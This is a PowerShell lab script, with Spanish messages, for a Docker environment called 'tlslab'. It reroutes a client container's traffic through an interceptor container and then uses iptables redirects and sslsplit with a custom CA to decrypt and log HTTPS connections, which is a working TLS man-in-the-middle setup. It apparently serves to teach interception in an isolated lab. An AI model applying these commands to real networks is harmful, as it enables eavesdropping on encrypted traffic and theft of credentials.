Write-Host "=== Activando MITM con sslsplit ===" -ForegroundColor Cyan

$stack = "tlslab"

function Get-ContainerIdByServiceName {
    param(
        [string]$service
    )

    $container = docker ps --format "{{.ID}} {{.Names}}" | Select-String "${stack}_${service}\."
    if (-not $container) {
        throw "No se ha encontrado contenedor para el servicio $service"
    }

    return ($container.ToString().Split(" ")[0])
}

function Get-ContainerIpInNetwork {
    param(
        [string]$ContainerId,
        [string]$NetworkName
    )

    $inspect = docker inspect $ContainerId | ConvertFrom-Json
    $ip = $inspect[0].NetworkSettings.Networks.$NetworkName.IPAddress

    if (-not $ip) {
        throw "No se ha podido obtener IP de $ContainerId en $NetworkName"
    }

    return $ip
}

Write-Host "`n[1] Obteniendo contenedores..."

$HX_ID = Get-ContainerIdByServiceName "hx"
$KX_ID = Get-ContainerIdByServiceName "kx"
$RX_ID = Get-ContainerIdByServiceName "rx"
$SX_ID = Get-ContainerIdByServiceName "sx"

Write-Host "HX = $HX_ID"
Write-Host "KX = $KX_ID"
Write-Host "RX = $RX_ID"
Write-Host "SX = $SX_ID"

Write-Host "`n[2] Obteniendo IPs actuales..."

$HX_IP   = Get-ContainerIpInNetwork $HX_ID "${stack}_red_a"
$KX_IP   = Get-ContainerIpInNetwork $KX_ID "${stack}_red_a"
$RX_A_IP = Get-ContainerIpInNetwork $RX_ID "${stack}_red_a"
$RX_B_IP = Get-ContainerIpInNetwork $RX_ID "${stack}_red_b"
$SX_IP   = Get-ContainerIpInNetwork $SX_ID "${stack}_red_b"

Write-Host "HX_IP   = $HX_IP"
Write-Host "KX_IP   = $KX_IP"
Write-Host "RX_A_IP = $RX_A_IP"
Write-Host "RX_B_IP = $RX_B_IP"
Write-Host "SX_IP   = $SX_IP"

Write-Host "`n[3] Configurando rutas para MITM..."

Write-Host "Configurando HX para que envie trafico hacia SX pasando por KX..."
docker exec $HX_ID /bin/sh -c "ip route del $SX_IP 2>/dev/null || true"
docker exec $HX_ID /bin/sh -c "ip route replace $SX_IP via $KX_IP dev eth0"

Write-Host "Configurando KX para reenviar hacia SX pasando por RX..."
docker exec $KX_ID /bin/sh -c "ip route del $SX_IP 2>/dev/null || true"
docker exec $KX_ID /bin/sh -c "ip route replace $SX_IP via $RX_A_IP dev eth0"

Write-Host "Configurando SX para responder a HX y KX pasando por RX..."
docker exec $SX_ID /bin/sh -c "ip route replace $HX_IP via $RX_B_IP dev eth0"
docker exec $SX_ID /bin/sh -c "ip route replace $KX_IP via $RX_B_IP dev eth0"

Write-Host "Activando forwarding en KX..."
docker exec $KX_ID /bin/sh -c "echo 1 > /proc/sys/net/ipv4/ip_forward || true"
docker exec $KX_ID /bin/sh -c "iptables -P FORWARD ACCEPT || true"

Write-Host "Activando forwarding en RX..."
docker exec $RX_ID /bin/sh -c "echo 1 > /proc/sys/net/ipv4/ip_forward || true"
docker exec $RX_ID /bin/sh -c "iptables -P FORWARD ACCEPT || true"
docker exec $RX_ID /bin/sh -c "iptables -F FORWARD || true"

Write-Host "`n[4] Limpiando reglas NAT anteriores en KX..."
docker exec $KX_ID /bin/sh -c "iptables -t nat -F || true"
docker exec $KX_ID /bin/sh -c "iptables -F || true"
docker exec $KX_ID /bin/sh -c "iptables -P FORWARD ACCEPT || true"

Write-Host "`n[5] Activando redirecciones HTTP/HTTPS en KX..."
docker exec $KX_ID /bin/sh -c "iptables -t nat -A PREROUTING -p tcp --dport 80 -j REDIRECT --to-ports 8080"
docker exec $KX_ID /bin/sh -c "iptables -t nat -A PREROUTING -p tcp --dport 443 -j REDIRECT --to-ports 8443"

Write-Host "`n[6] Limpiando logs anteriores..."
docker exec $KX_ID /bin/sh -c "mkdir -p /root/mitm/logdir"
docker exec $KX_ID /bin/sh -c "rm -f /root/mitm/connections.log"
docker exec $KX_ID /bin/sh -c "rm -f /root/mitm/logdir/*.log"

Write-Host "`n[7] Parando sslsplit anterior si existia..."
docker exec $KX_ID /bin/sh -c "pkill -f sslsplit 2>/dev/null || true"

Write-Host "`n[8] Comprobacion de rutas..."

Write-Host "`n--- Ruta en HX ---"
docker exec $HX_ID /bin/sh -c "ip route"

Write-Host "`n--- Ruta en KX ---"
docker exec $KX_ID /bin/sh -c "ip route"

Write-Host "`n--- Ruta en SX ---"
docker exec $SX_ID /bin/sh -c "ip route"

Write-Host "`n[9] Reglas NAT actuales en KX:"
docker exec $KX_ID /bin/sh -c "iptables -t nat -L -n -v"

Write-Host "`n[10] Arrancando sslsplit en KX..."
Write-Host "Esta terminal quedara ocupada. Para parar sslsplit usa Ctrl+C." -ForegroundColor Yellow
Write-Host "Abre otra terminal para lanzar los curl desde HX." -ForegroundColor Yellow

docker exec -it $KX_ID /bin/sh -c "cd /root/mitm && sslsplit -D -l /root/mitm/connections.log -S /root/mitm/logdir -k /root/mitm/certauth.key -c /root/mitm/ca.crt ssl 0.0.0.0 8443 tcp 0.0.0.0 8080"